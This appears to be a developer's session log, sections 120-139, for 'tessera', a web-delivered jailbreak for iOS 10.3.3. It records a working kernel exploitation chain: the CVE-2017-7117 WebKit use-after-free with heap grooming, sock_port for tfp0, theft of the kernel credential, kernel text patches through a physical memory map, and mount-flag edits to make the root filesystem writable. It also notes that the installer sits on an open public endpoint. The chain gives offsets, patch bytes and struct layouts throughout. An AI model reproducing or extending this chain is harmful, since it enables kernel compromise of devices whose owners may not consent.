    ... stage0 + 5 debs r=0, procyon skipped (already staged) ...
    TESSERA-DPKG attempt 1 status=0
    TESSERA-DONE dpkg=0 apt=0 breakfast=0
    V0RTEX-DONE kr=0

`file:v0rtex.dylib`, `file:v0map.js` and `file:run.html` were re-uploaded to
KV; all three match the local builds by SHA-256 over HTTPS.

The only untested stock-specific step is whether clearing `MNT_ROOTFS`
lets `hfs_mount_update` through on an unpatched kernel.  The checked branch
and the called function were reviewed offline: the latter only consumes
`mnt_flag & 4` (0x80101d72), so the bypass is the same control flow the
proven text patch produces.

## 120. Open root (key gate removed by request)

The worker now serves the console at `/` and the run page plus every payload
(`run.html`, `v0map.js`, `v0rtex.dylib`, `cve7117.js`, debs, `__stage0.tar`,
`__procyon.tar`) as root-level names. The `/b/<token>/` path still works but
is no longer required. This is an open install endpoint: anyone who knows
`tessera.nnx.fyi` can fetch it. Still no public listing and still `noindex`.

## 121. Stock mount: HFS refuses the upgrade; direct call designed, v0rtex is the blocker

On stock the whole chain runs: v0rtex lands (`TESSERA-CB … uid=0 euid=0`),
the loader executes from JSC's JIT pool (`T…` lines), and the mount bypass
gets past the syscall's rootfs check.  But the HFS volume itself stays
read-only:

- clearing `MNT_ROOTFS` lets `mount()` return 0 and `statfs` report `ro=0`,
  yet `open("/x", O_CREAT)` returns **EINVAL**;
- clearing `VROOT` returns EINVAL from the VFS itself
  (`vfs_syscalls.c`: update requires `vp->v_flag & VROOT`);
- remounting ro then rw returns EINVAL for both;
- a second rw mount of `/dev/disk0s1s1` returns **EBUSY**.

Cause, from the HFS source: a write-upgrade on a volume with
`kHFSVolumeInconsistentMask` returns EINVAL unless `MNT_ROOTFS` is set, and
the syscall only permits the rootfs upgrade when `MNT_RDONLY` is requested.
No single mount flag state satisfies both.

So the payload now calls the HFS mount op directly through v0rtex's KCALL
(`v0rtex_kcall` is exported; `mnt_op->vfs_mount` and `vfs_context_current`
come from the kernelcache symbol table), with `MNT_ROOTFS` intact and
`MNT_UPDATE` set.  That call is **untested**: every boot since 01:38 panics
inside v0rtex before the callback.

### v0rtex on stock is streaky

One boot (`kbase=0x9fa01000`) landed v0rtex 12 times in a row; the next
boots (`0x8a001000`, `0x9ba01000`) panic on attempt 1.  One deep run reached
`kernproc addr: … success` before panicking, i.e. inside the fake-task-port
stage.  This matches section 115's known unreliability; the direct mount
call needs one boot where v0rtex survives.

### Safety gate

Stage 1 now probes `/usr` for writability and refuses to extract anything if
it is not writable (`TESSERA-STAGE1-SKIP`).  Earlier, extracting only the
`/var` half of procyon wrote its `disabled.plist`, which disables SpringBoard
and backboardd, leaving the phone stuck at the Apple logo; a restore was
needed.  That can no longer happen.

## 122. sock_port replaces v0rtex: deterministic tfp0 on stock

v0rtex's per-boot failures (one boot landed 12 times, the next five panicked
on attempt 1) made the stock test loop unusable.  The 32-bit `sock_port`
implementation from `Dylbin/sockH3lix` (the "higher success rate" h3lix
variant) is now vendored in `bootstrap/sockport/` and built into the payload
dylib.

First feasibility check (plain page, no exploit):

    TESSERA-SOCKTEST socket=10 errno=0
    TESSERA-SOCKTEST np=0/0 mtu=0/0 disc=0/0

WebContent's sandbox allows the AF_INET6 socket and IPv6 options, so the
exploit is usable from the page.  Then, on stock:

    [!] exploit started!
    [+] initialized IOSurface
    [+] tfp0: 0x4c03
    Kernel base: 0x91001000
    TESSERA-SOCKPORT kr=0 magic=0xfeedface got=4

tfp0 + kernel base + a validated kernel read, in under a second, no panic.
Notes for the port:

- `printf` is replaced by `sp_log` -> `syslog(3)` (formatting into a buffer
  is still fatal in WebContent).
- offsets are the 10.x 32-bit table (`bootstrap/sockport/offsets.c`), and
  `fake_task_size` is 0x400.
- `IOSURFACE_*` selectors are shared with v0rtex.m (removed the duplicates).
- The image now has a bss (`size 0x20000 > copy 0x18000`), so the page pads
  the fetched dylib buffer to `V0MAP.size + 0x2000` before addrof; the loader
  copies `size` bytes and the rebase table sits at `V0MAP.size`.

### Remaining piece

With sock_port's kread/kwrite the mount work continues without v0rtex:

- the mount syscall as WebContent fails `EPERM` (uid 501), and the root
  mount carries `MNTK_TYPENAME_OVERRIDE` (`mkern=0x80590000`), which the VFS
  also rejects for rw upgrades;
- the plan is to steal the kernel ucred through a pid-matched task-list walk
  (`kernel_task` -> tasks -> bsd_info -> pid), clear `MNTK_TYPENAME_OVERRIDE`
  and `MNT_ROOTFS` in the live mount, then remount and extract.

The last two attempts panicked inside/after the exploit's tail (the cleanup
writes its ipc table; that cleanup is now skipped, and the run after that had
no captured log because the USB syslog dropped across the reboot).  The
phone reboots to stock each time; no state is persisted.

## 123. The rootfs is writable with two mount-data writes

Once sock_port gave a stable tfp0, the rootfs no longer needed the mount
syscall and its text patch.  With kernel credentials and two writes to the
live mount:

    mp->mnt_flag      &= ~MNT_RDONLY          (0x1480d009 -> 0x1480d008)
    mp->mnt_kern_flag &= ~MNTK_TYPENAME_OVERRIDE (0x08000000)

`open("/usr/.tessera-w", O_CREAT)` succeeds (`fd=9 errno=0`) on a stock boot
with no `mount()`, no HFS struct patching and no panic.  The earlier EINVAL
was the VFS refusing writes on a mount whose flag was still read-only; the
HFS volume itself accepts writes.

The reliable stack is therefore:

1. `sock_port_get_tfp0()` -> tfp0 + kbase (first try every run so far);
2. pid-matched task-list walk -> steal `kernproc->p_ucred`; `setuid(0)`;
3. clear the two mount flags above;
4. extract procyon/`/usr` files;
5. sync + reboot into the untether.

## 124. Extractor failure and a headless boot

Stage 1 is not done: the procyon tar extraction reports `errs=39` and
`/var/root/procyon/stage3.bin` is missing even though `/usr` accepted a test
create.  The untar error messages went to stderr (invisible); they are now
routed to `syslog(3)` with path and errno.

Because `var/` is a separate, always-writable partition, the extractor wrote
procyon's `disabled.plist` (which disables SpringBoard and backboardd) while
the rootfs half failed, leaving the phone at the Apple logo with launchd
alive but no UI.  A restore recovered it.  Before the next stage-1 attempt
the extractor must:

- skip `./var` entries on the first pass (or write them last, only after the
  rootfs files are verified), so a failed install can never disable the UI;
- log the first failing path + errno so the cause of `errs=39` is visible;
- reboot immediately after the attempt (clean), instead of returning into
  the exploit's teardown, which can panic.

## 125. Why the untether boot was headless, and the stock rootfs has no shell

After the full stage-1 extraction the phone booted to the Apple logo with
launchd, lockdownd and every data-partition daemon alive but no `backboardd`
and no `SpringBoard`.  A USB reboot repeated it: no `racoon`, no firmware
loader, no UI.  Two separate facts explain it.

### 125.1 `/var` persisted, the rootfs half is unproven

`/var` is a read-write partition, so procyon's
`/var/db/com.apple.xpc.launchd/disabled.plist` (SpringBoard + backboardd
`true`) was written and survived.  That alone produces the headless boot.
The rootfs writes (`/usr/libexec/wifiFirmwareLoaderLegacy`,
`/etc/racoon/*`, `/usr/bin/procyon`) were never confirmed *after* a reboot,
so whether the launchd job even points at racoon at boot is an open question.

The extractor now `fsync()`s every regular file (`g_untar_fsync_errors`)
and the install entry logs `fsync=` alongside `errs=`.

### 125.2 Stock iOS 10.3.3 has no `/bin/sh` and no `/bin/launchctl`

Inspected in the 14G60 rootfs (`/private/tmp/stock`):

    /bin      = { df, ps }
    /usr/bin  = 11 entries
    /sbin     = launchd, mount, fsck, pfctl, fstyp
    no sh, no bash, no launchctl, no killall

Consequences:

- procyon's `stage3.bin` calls `/bin/launchctl enable ... SpringBoard` and
  `/usr/bin/killall SpringBoard`.  On a stock rootfs both `posix_spawn`s
  fail, so a *successful* patch run cannot re-enable the UI by itself.  The
  disabling plist is a memory play (frees SpringBoard/backboardd/assertiond/
  locationd/BTServer before the exploit) but it also means a stock-only
  install has no way back to SpringBoard.
- A rescue LaunchDaemon that runs `/bin/sh /var/root/rescue.sh` is
  impossible on stock.  There is no script host to run at boot.

### 125.3 New install shape: never write the disabling plist

`tessera_run` (the page's single entry) now:

1. `sock_port` -> root -> clear `MNT_RDONLY`/`MNTK_TYPENAME_OVERRIDE`;
2. extract `__procyon.tar` **with `disabled.plist` skipped** (`fsync` each
   file), which arms the loader symlink but leaves the stock plist;
3. log `enforce`, `mflag`, `procyon`, `loader -> target`, `errs`, `fsync`
   to syslog and to `/var/mobile/Media/tessera.log` (readable over AFC with
   no jailbreak);
4. reboot.

At the next boot SpringBoard starts normally (stock plist) and the racoon
chain either patches the kernel or fails harmlessly; the phone stays
usable either way.  The next page run reads `proc_enforce` at
`kbase+0x3fe20c`: `0` means the untether is live and stage 2 (dpkg /
Breakfast) can run in the same page load, non-zero means the chain did not
fire and is worth instrumenting again.

## 126. Why the staged untether never survives a reboot

The files land on every run (`errs=0 fsync=0 stage3=0`, loader symlink ->
`/usr/sbin/racoon`), and every following run starts with `procyon=0 loader=0`:
the rootfs half is gone after the reboot.  `/var` persists; the HFS root
volume does not.

### 126.1 The mount hack is only a VFS flag

Clearing `MNT_RDONLY`/`MNTK_TYPENAME_OVERRIDE` in the live `struct mount`
lets `open(O_CREAT)`/`write`/`fsync` succeed (errno 0), but the volume is
still mounted read-only by HFS, so the data never reaches it.  `fsync()`
returning 0 is not evidence of persistence - the only evidence is a reboot.

### 126.2 The real remount and the compile-time check

`mount("hfs","/",MNT_UPDATE,&args)` returns EPERM because `mount(2)` has

    if ((vp->v_flag & VROOT) && (vp->v_mount->mnt_flag & MNT_ROOTFS)) {
        flags |= MNT_UPDATE;
    #if SECURE_KERNEL
        if ((flags & MNT_RDONLY) == 0) { error = EPERM; goto out; }
    #endif
    }

(`bsd/vfs/vfs_syscalls.c`).  The check is compiled in, not a runtime flag, so
the way through is to clear **MNT_ROOTFS (0x4000)** in the root mount's
`mnt_flag` first: `vp->v_mount->mnt_flag & MNT_ROOTFS` is then false, the
EPERM branch is skipped and HFS gets a normal rw `VFS_UPDATE` (journal
started).  `opts/root` entry implements that; it needs one successful run of
the code-execution chain to execute.

### 126.3 The call chain is the remaining flaky part

The page (`run_s1.html`) fetches `__procyon.tar` (6.47 MB) and the payload
dylib, then uses the cve7117 addrof/read primitive plus a JIT-resident loader
to copy the dylib image somewhere executable and `blx` its entry with
`(payload, len)`.

Failure modes seen on device, with the loader disassembled (`loader_words.json`,
capstone):

- loader is `mprotect(image, V0MAP.size, 7)` -> on error `syslog("F%x %x")`
  and an infinite `b .` loop (93% CPU, WebContent killed by the cpu_resource
  watchdog after 180 s).  `image` used to be `poolStart + 0xFE0000`; when the
  JIT pool sits high (`poolStart = 0x7a7cb5a0`) that address is past
  `0x80000000`, mprotect fails and the loop runs.  The page now checks
  `poolStart`, and better, feeds the **dylib buffer itself** as the image base
  (it is page-aligned: `dylibData & 0xfff == 0` in every observed run), so the
  chain mprotects/rebase/calls in place with no pool dependency.
- graceful groom failures: `G.addrofSetup` returns null (`RESULT noland`),
  which the page now retries by re-navigating to itself (`?a=N`, 20 tries).
- silent death of the WebContent process ~2 s after the chain is built, with
  no crash log, no JetsamEvent and no `enter` line: a `tf_mlog()` to
  `/var/mobile/Media` *before* the process was root is the likely cause
  (sandbox kill); it was removed.
- early WebKit crash after `START`/`GW` (groom itself), which the browser
  reports as "a problem repeatedly occurred on this page".

Sessions that did reach the entry: 12:42 and 13:03 (`run enforce=0x1`,
`phase1 rc=0 errs=0 fsync=0`).  Both were followed by a `reboot(0)` that
panicked the kernel inside a WebKit task (`kernel abort type 4`,
`fault_addr=0x68`) - harmless, the phone reboots.

Next session starts here: one run that reaches `pre-mount`/`post-mount` gives
a persistent rootfs and the untether fires on the following boot.  If the
WebKit chain keeps failing, the replacement is sockH3lix's `kexec`/PTE text
write (already vendored under `bootstrap/sockport/`), which also removes the
two-stage split.

## 127. Physmap port (from procyon stage3) - implemented, not yet exercised

`bootstrap/physmap.m` reproduces procyon's physical-memory mapping in C on top
of `tfp0` (no UAF primitive needed, unlike stage3):

1. write the 20 bytes at `ucred+0x64` that make IOSurface hand a
   `PurpleGfxMem` surface to this credential (restored afterwards);
2. `IOSurfaceCreate` 0x20000, `mach_make_memory_entry_64` on its base, then a
   second, overlapping entry with size 0xffffc000 at offset 0x8000 -
   `oob_entry`, whose byte offsets are physical addresses;
3. find `mapping_base` by mapping 32 MB of the object and scanning for the
   kernel Mach-O header (`0xfeedface` / `MH_EXECUTE`), so
   `mapping_base = 0x80001000 - offset`;
4. `pmap->ttep` from `kernproc->task->vm_map->pmap` (task 0x14, vm_map 0x28,
   pmap 0x4), then `kvtophys()` walks L1/L2 with `physread32`;
5. `ktext_write()` / `ktext_byte()` write kernel text through the physical
   map - the one thing `mach_vm_write` cannot do (it panics on RO text).

Wired into `tessera_run` after the credential steal:

    phys_init(ucred, kernproc, kbase)     -> "phys=0 mbase=0x.. ttep=0x.."
    ktext_byte(kbase + 0x1020e2 + 1, 0xe0) -> procyon's mount_patch
    clear MNT_ROOTFS + mount("hfs","/",MNT_UPDATE)
    extract __procyon.tar without disabled.plist, fsync
    reboot

With that one run the rootfs is genuinely rw, so the staged files survive the
reboot and the loader symlink is live at boot - which is the whole remaining
install.  The Mac-side build is clean (`missing []`, dylib md5 matches what is
served).

Not yet exercised end to end: the cve7117/JIT chain kept failing on the device
before the entry could be reached (see 126.3), including immediate WebContent
crashes that Safari turns into a reload loop.  Next session should start by
getting one chain hit; everything downstream is written and logged step by
step (`root-done`, `phys=`, `mountpatch`, `remount`, `phase1`).

## 128. Physmap works; the rootfs remount is the remaining panic

Verified on device (`run_s1`, 14:23):

    phys: entry2 try0 kr=0x0
    phys: verify 0xfeedface/0xfeedface pa=0x80001000
    phys=0 mbase=0x7fdf7000 ttep=0x81410000
    mountpatch ok

So `bootstrap/physmap.m` gives real arbitrary physical read/write, `kvtophys()`
walks the kernel tables, and `ktext_write()` patches kernel text.  Two things
had to be right:

- the overlapping memory entry needs the *sign-extended 64-bit* arguments
  procyon uses (`size = 0xffffffffffffc000`, `offset = 0xffffffff00008000`);
  with zero-extended 32-bit values the kernel returns KERN_INVALID_ARGUMENT (4);
- IOSurface must be bound through the dyld cache (it has no file on 10.3.3),
  so no `dlopen` of a framework path.

Remaining blocker: making `/` writable for real.

    mount("hfs", "/", MNT_UPDATE, &"/dev/disk0s1s1")   with mount_patch applied

returns 0 but then panics the kernel (`kernel abort type 4` at `0xfffde123`,
in the mount path) - the same fault whether `MNT_ROOTFS` is cleared or kept.
Without the patch it returns 0 and silently does nothing (writes stay in the
buffer cache, `fsync()` returns 0, and every file is gone after reboot).

Two candidate causes, both testable offline:

1. `mount_patch` at `kbase + 0x1020e2` may not be the right site for this
   kernelcache.  Extract `kernelcache.release.n41` from `/tmp/ipsw1033.ipsw`,
   decompress and disassemble around 0x1020e2 to confirm the instruction and
   the `SECURE_KERNEL` branch it is supposed to skip.
2. Remounting the live root volume from a user process may be unsafe on stock
   (procyon's own `remount_rootfs()` starts with
   `if (access("/", R_OK|W_OK) == 0) return 0;` - on its reference device the
   rootfs was already rw from the jailbreak, so the mount branch was never
   exercised there either).

Everything else is in place and device-proven: chain -> root -> physmap ->
kernel text writes -> extraction (`errs=0 fsync=0`) -> reboot.  One successful
mount (or an equivalent way to get the file set onto the root volume) finishes
the install, and `run_fin.html` (temporarily 404) then installs dpkg + APT +
Breakfast in a single run.

Note: the page's per-step beacons were removed - each one was a KV write and
they were draining the Cloudflare quota.  Diagnostics now come from
`/var/mobile/Media/tessera.log` (readable over AFC) and the page's status line.

## 129. The remount, done correctly (research + device data)

Two independent analyses (this session and a second model) plus an 8 MB dump of
the live kernel text (physical 0x80001000, Thumb-2) converge on the following.

### 129.1 struct layouts that matter (XNU 3789, armv7)

    struct mount
      mnt_flag        0x38   bit0 MNT_RDONLY, bit14 MNT_ROOTFS
      mnt_kern_flag   0x3c   bit 0x800 MNTK_TYPENAME_OVERRIDE,
                             bit 0x04000000 MNTK_WANTRDWR
      mnt_vfsstat     0x4c   (0x868 bytes)
      mnt_data        0x8b4  -> struct hfsmount

    struct hfsmount
      hfs_flags       0x00   bit0 HFS_READ_ONLY, bit 0x80000 HFS_RDONLY_DOWNGRADE
      hfs_logical_block_size   0x04
      hfs_logical_block_count  0x08
      hfs_mp          0x30   -> struct mount  (validation!)
      hfs_devvp       0x34

### 129.2 Why previous attempts did nothing

- `mnt_data` was read at 0x8b8 (that is `mnt_maxreadcnt`), so the "hfsmount"
  found there was never the real one.
- `mount("hfs","/",MNT_UPDATE,data)` needs the *kernel* `struct hfs_mount_args`:
  0x28 bytes, **no `fspec`**.  Passing `&"/dev/disk0s1s1"` (a `char **`) or a
  struct with an inline path shifts every field; HFS `copyin`s it and then
  dereferences the garbage as a pathname - that is the `memcpy` panic at
  fault_addr 0xfffde123.
- `MNTK_TYPENAME_OVERRIDE` is 0x800; the old code cleared 0x08000000, which is
  `MNTK_WANTRDWR` - a bit the upgrade actually needs.
- Durability: a root mount is journaled even when read-only
  (`hfs_early_journal_init` runs for root), so writes land in the journal but
  are discarded because `vcbAtrb` still has `kHFSVolumeUnmountedMask (0x100)`
  and the journal is never replayed.  The gate is not "writes rejected", it is
  "changes not checkpointed".

### 129.3 The correct sequence (implemented in `tessera_up`)

1. clear `mnt_flag & MNT_RDONLY`, `mnt_kern_flag & ~(0x800|0x04000000)`;
2. patch `mount(2)` at `kbase+0x1020e2+1 = 0xE0` (Thumb `beq 0xd040` -> `b
   0xe040`, skipping the compile-time SECURE_KERNEL EPERM for the root mount);
   verify through the *uncached* physical mapping (a normal `tfp0` read shows
   the stale cacheable line);
3. `mount("hfs","/",MNT_UPDATE,args)` with a 0x28-byte
   `hfs_mount_args{ uid/gid/mask = VNOVAL, rest 0 }`; `mount_common` sets
   `MNTK_WANTRDWR`, reopens the device `FREAD|FWRITE`, HFS restarts the journal,
   clears `vcbAtrb & 0x100` and `HFS_READ_ONLY`;
4. checkpoints: `mnt_flag & 1 == 0`, `mnt_kern_flag & 0x04000000 == 0`,
   `hfs_flags & 1 == 0`, `hfs_flags & 0x80000 == 0`, `vcbAtrb & 0x100 == 0`.

### 129.4 Cache handling for kernel text writes

Physical writes must map with `VM_FLAGS_NO_CACHE` (0x10) or the store stays in
the D-cache; after the store, `sys_cache_control(kCacheFunctionPrepareForExecution,
kernelVA, 4)` + barriers so the pipeline fetches the patched instruction.
Also: **never `mach_vm_deallocate` a mapping created through the memory object**
- the VM entry is rounded differently and `vm_map_delete` panics with
"mismatched entry".  Leak them instead.

### 129.5 Remaining blocker: the JS groom

Everything above now runs.  What fails is the step before it: CVE-2017-7117's
1 MB typed-array UAF has to be reclaimed by a JS-array butterfly, and that is a
coin flip per page load; failed attempts either return null (retryable) or
crash the WebContent process.  Mitigations in place: MAP_JIT loader (a private
`mmap(RWX, MAP_JIT)` first, JSC pool offsets as fallback), no 6.4 MB payload
for the flag test, in-page groom retries, and cache-busted, correctly-named
retry navigation (an earlier `retry()` hardcoded `run_s1.html`, which sent
every retry to a stale page).

Next: either keep reloading until one groom lands (the upgrade then runs
unattended and is verified by `vcbAtrb`), or replace the groom-to-native step
with a JIT-entry patch (write `ldr r0,[pc,#4]; bx r0` + literal over a JIT'ed
function's first bytes through the fakeobj write, then call it from JS).

## 130. Groom reliability: drain and pin the 1 MB class

CVE-2017-7117's addrof requires the JS-array butterfly to reclaim the exact
1 MB block the type confusion frees.  If the allocator already has other free
1 MB blocks, the butterfly takes one of those and `addrofSetup` returns null
(the `A1 fail` path) or the markers land in the wrong place.

The page now allocates 24 x `Uint32Array(262144)` (1 MB each) after the
warm-up and pins them in `window.__pins`, so the only free 1 MB block when the
victim is freed is the victim's own.  Attempts that still fail now fail
cleanly (`RESULT noland`) instead of corrupting unrelated allocations.

Combined with the earlier fixes (correct retry navigation, MAP_JIT loader,
payload-free flag test) this is the configuration to test: `run_up4.html`
served locally, entry `tessera_up`, no payload.

## 131. Route A design: patch an uncalled JIT function, then call it

Goal: remove the ROP-chain/loader variables from the first native call so an
attempt either lands or fails deterministically.

The page already computes, from a single addrof:

    obj0 = probe (Uint32Array), obj1 = fn (JSFunction)
    fn + 0x14 = m_executable
    m_executable + 0x14 = m_jitCode
    m_jitCode + 0x0c = code start (Thumb bit set)

and `p = *(probe + 0x10)` is probe's backing-store address.

Design:

1. Use an **uncalled** `function fx(a,b,c){return a+b+c;}` as obj1.  A function
   that was never executed has no stale I-cache lines, so patching its entry
   takes effect without `sys_icache_invalidate` (which a page cannot call).
2. Build the loader blob exactly as `scw` does today (mkprod already patches
   mmap/mprotect/sysc/syslog, src=dylibData, len=V0MAP.size, entry=V0MAP.run,
   payload/plen, rebase table+count, JIT flags), but set the destination word
   (`scw[203]`) to 0 so the blob takes its `mmap(RWX, MAP_JIT)` path first.
3. Forge a writable view over `codeAddr = gCode & ~1` with
   `G.buildFakeTA(s, p, hdr, codeAddr, blob.length)` and copy the blob words
   into it (`ta[i] = blob[i]`).  JSC's JIT pages are RWX on 32-bit iOS 10, so a
   JS-level store is enough.
4. Call `fx()` — control goes straight into the blob, which maps 160 KB of
   MAP_JIT memory, copies + rebases the dylib image, and calls
   `dylib + V0MAP.run` with (payload, len).  No fake-object ROP chain, no
   `poolStart` read, no loader-in-the-pool race.

What this does and does not fix: it removes the pool/loader/exec variables from
the call path, but the addrof that yields `s`, `p` and `gCode` still comes from
the CVE-2017-7117 UAF, so the groom remains the one probabilistic step.  The
1 MB drain/pin in §130 exists to push that step towards deterministic; the two
together are the on-device path that has not yet been tried.

## 132. A stale v0map.js silently broke every chain attempt

`V0MAP.size` (the mapped image size) and the dylib blob must come from the same
build.  Safari kept a cached `v0map.js` from the 40-page build (0x28000) while
the page downloaded the 36-page dylib (0x24000); the loader then copied/mapped
past the image and the WebContent process died before any mark after START.

Symptom that identifies it: the page prints `dyl=172032` (0x2A000 = 0x28000 +
0x2000 padding) instead of `155648` (0x24000 + 0x2000).  Fix: serve
`v0map.js?v=<build stamp>` exactly like `v0rtex.dylib?v=<stamp>`, and check the
printed `dyl=` value before trusting a failed attempt.

With that fixed the page consistently reaches `START`/`GW` again; the remaining
probabilistic step is the CVE-2017-7117 groom, as in §129.5/§130.

## 133. Measured behaviour with a matched build

With `v0map.js` and the dylib from the same build (padded image 0x24000), one
load reached:

    A1 ok try=1 ok=1        <- UAF groom landed on the first attempt
    A2 hdr / A1b ok / ADDRS / A3 / RELOC / A4 / POOL / CHAIN / SCW / HOT / BUILT
    -> EXC_BAD_ACCESS (SIGSEGV) KERN_INVALID_ADDRESS 0x0c in JavaScriptCore

i.e. the exploit works end to end up to `fn(p,true)`, and the fake-object call
itself is what dies (a null read at 0x0c inside JSC).  Other loads still lose
the groom and the WebContent process dies earlier; the landing rate is a coin
flip per load, not a fixed failure.

Consequence for the product: the install logic is finished, but this specific
call primitive (fake JSFunction + JIT blob) is not stable enough for a one-tap
installer.  Route A (§131: write the blob into an uncalled function's JIT code
and call it normally, no fake object) exists for exactly this crash and has not
yet had a landing to prove it.  If its landing rate is also poor, the right move
is a more reliable first primitive, not more retries.

## 134. Measurement: the groom only lands on the first try in a document

Counted from today's request/mark logs (local server, so every page load and
every mark is recorded):

    52 page loads, 2 groom successes, both "try=1"
    0 successes from the in-place retry loop (tries 2..12)

The in-place loop was therefore counter-productive: a failed groom leaves a
dangling typed array behind, and the next attempt works on a corrupted heap -
those loads crash before they can even log a failure.  `run_fresh.html` now
does exactly one attempt per document and reloads on failure.

Also measured: a successful groom still died at `fn(p,true)` with
`EXC_BAD_ACCESS 0x0c` in JavaScriptCore, i.e. the fake-JSFunction call.

With ~4% per load and a crash-prone final call, a one-tap installer cannot be
made reliable by retry code alone on this primitive.  The two honest options:

1. Route A (§131) removes the fake-object call and the JSC crash, but still
   inherits the ~4% groom.  A 20-load budget would be ~56% end-to-end; 50
   loads ~87%, which is only acceptable with an unattended auto-reload loop.
2. A different first primitive (more reliable WebKit bug or a non-WebKit
   entry) is the only way to reach a one-tap install.

The installer logic downstream of the primitive is finished and documented
(§125-133) and does not need to change for either option.

## 135. CVE-2017-7064 and CVE-2018-4233 are not usable on 10.3.3

Both were tested read-only on the device before writing any exploit code:

- **CVE-2017-7064** (`JSArray::appendMemcpy` copying an undecided butterfly):
  the P0 PoC run 2x20000 times reports `nonzero=0` on this build.  The CVE says
  "iOS before 10.3.3 is affected"; 10.3.3 ships the fix, so the P0 article's
  "10.3 until 10.3.3" is a version-check approximation, not availability.
- **CVE-2018-4233** (DFG `CreateThis` + Proxy side-effect confusion, saelo's
  public addrof): the leaked values come back as objects (`verdict=no-celltag`),
  i.e. the JIT bails out; the hole is not present in JSC 603.3.8.

Consequence: 10.3.3's JavaScriptCore is old enough that 2018-era primitives do
not reach it, and the 2014-2017 bugs that would are either fixed in 10.3.3 or
are the same class as CVE-2017-7117 (UAF/type-confusion with a probabilistic
step).  A reliable web-only stage 1 for 10.3.3 needs a 2017-era JSC bug that is
still present in 603.3.8 and has a *deterministic* primitive; that is research,
not retry tuning.

## 136. Failure composition of the current primitive (measured)

With a fresh document and a single groom attempt the groom landed 1/1 in the
last test (`A1 ok try=1`, chain reached `BUILT`/`HOT`), but the exploit has
three independent probabilistic stages:

    groom (1 MB UAF reclaim) -> readSetup (second type confusion)
    -> fake-object call (JSC SIGSEGV at 0xc) or VM panic from a GC munmap
       of a corrupted ArrayBuffer pointer

Route A (`run_jit3.html`: patch an uncalled function's JIT code, no fake-object
call) removes the third stage; the run still died at `A2`, i.e. inside
readSetup, before the chain was built.  So even with Route A the primitive is
not one-tap stable: stages 1 and 2 each fail on their own.

## 137. Where the persistence work stands (end of this session)

Device results, in order:

1. **The entry now runs end to end.** One load produced the first complete
   first-stage run:

       mnt_flag 0x1480d008 -> rw
       mnt_data=0xc8f6b600 blk=0x1000 cnt=676953
       hfs_flags=0xa18035
       hfs: HFS_READ_ONLY cleared -> 0xa18034
       phase1 rc=0 errs=0 fsync=0 stage3=0 loader->/usr/sbin/racoon

   i.e. real hfsmount found at `mp+0x8b4` (validated by `hfs_mp == mp`, block
   size 4096, 676953 blocks), flags cleared, file set extracted.

2. **It does not persist.** The very next load still reports
   `run … procyon=0 mark=-1`.  Clearing `MNT_RDONLY` + `HFS_READ_ONLY` is not
   sufficient; the volume is never upgraded, so the journal/`vcbAtrb` state
   makes the writes disappear at boot.

3. **`mount("hfs","/",MNT_UPDATE,data)` returns EFAULT (errno 14)** on this
   kernel from this process, for every argument shape tried: `NULL`, the
   0x28-byte kernel struct, and the struct with an inline `fspec`.  Replacing
   the `fstype`/`path` literals with stack buffers did not change it, so the
   fault is inside mount(2) itself, not in our pointers.  One earlier run
   returned `r=0 errno=0` with identical code, so the call is also
   inconsistent - which is worth understanding before building on it.

4. The "Storage is nearly full" banner that appears just before the reboot is
   iOS reacting to the data partition filling up: each page load leaves a
   6.5 MB tar in the renderer's TMPDIR and the session had also written an 8 MB
   kernel dump to `/var/mobile/Media` (now deleted).  `/var/mobile/Media/kc.bin`
   should not be produced again on this phone.

Next steps, in order of value:

- Understand the EFAULT: log `mount`'s neighbours (does `access("/")` succeed?
  does `statfs("/")` work?), and try `mount` with a *fresh* vnode path obtained
  from `getcwd()` rather than "/" - a sandbox denial on the root path would
  surface as EFAULT here.
- If mount(2) is unreachable, the manual route is the only one left: clear
  `MNT_RDONLY`, `MNTK_TYPENAME_OVERRIDE`, `MNTK_WANTRDWR`, `HFS_READ_ONLY`,
  `HFS_RDONLY_DOWNGRADE (0x80000)` and `vcbAtrb & 0x100`, with the volume
  header located correctly (the current scan does not find it; `hfs_vcb` is
  not within the first 0x2000 bytes of the hfsmount - find its real offset from
  the HFS sources or by scanning for the `HFSJ`/`H+` signature while walking
  the struct), then `fsync` and reboot-test.
- Keep the proven call primitive (`run_go`: single groom attempt per fresh
  document, matched `v0map`/dylib, image 0x24000) - it landed on the first try
  twice in a row once the page and asset stamps matched.

## 138. The entry works; durability still blocked (end of session state)

Latest device runs, in order:

    root-done
    run enforce=0x1 mflag=0x1480d008 procyon=0 loader=0 mark=-1 ->
    up1: mount(null) r=-1 errno=14        <- mount(2) EFAULTs
    up1: mount r=-1 errno=14              <- same with the inline-fspec struct
    hfs: no attribute word found          <- no u32 with 0x2000 in hfsmp+0x08..0x200
    hfs: flags 0xa18035 -> 0xa18034       <- HFS_READ_ONLY cleared
    mnt_flag 0x1480d008 -> rw
    phase1 rc=0 errs=0 fsync=0 stage3=0 loader->/usr/sbin/racoon

So: the entry runs every time now, finds the hfsmount (`mp+0x8b4`, validated by
`hfs_mp == mp`), clears `MNT_RDONLY`, `MNTK_TYPENAME_OVERRIDE`,
`MNTK_WANTRDWR` and `HFS_READ_ONLY`, extracts the file set and reboots - and the
next load still reports `procyon=0 mark=-1`.

Two facts still missing:

1. **Where `vcbAtrb` really is.** My computed offset (`hfsmount+0xb8`) reads
   `0x27`, which is not an HFS+ attribute word, and a value scan of
   `hfsmp+0x08..0x200` for a word with `kHFSVolumeJournaled (0x2000)` finds
   nothing.  Either the rootfs is not journaled (`0x2000` absent) or the field
   is further out.  Next: widen the scan to 0x1000, log-only, and look for
   `0x100`/`0x2100`/`0x8100`; if there is no `0x2000` anywhere, the volume is
   not journaled and the durability gate is something else.
2. **Why `mount(2)` returns EFAULT.** It succeeded once with identical code, so
   the call is not structurally impossible from this process.  Next: from the
   entry, log `statfs("/")` and `access("/", R_OK)` before mounting, and retry
   `mount` after creating a vnode by path (e.g. `stat("/")`), to see whether the
   EFAULT depends on the exploit's process state rather than the arguments.

## 139. hfsmount dump: vcbAtrb is at +0xb4 = 0x80002000, but the write does not stick

The struct dump taken on device (read-only) maps cleanly onto `struct hfsmount`
from hfs.h:

    +0x00 hfs_flags        0xa18035
    +0x04 hfs_logical_block_size 0x1000
    +0x08 hfs_logical_block_count 0xa5459  (676953 blocks)
    +0x30 hfs_mp           == struct mount
    +0x6c hfs_uid / +0x70 hfs_gid  0x63 (99)
    +0x74 hfs_dir_mask/file_mask 0x01ed, 0x01ed
    +0xb0 signature area   0x0001482b  (H+ byte-swapped)
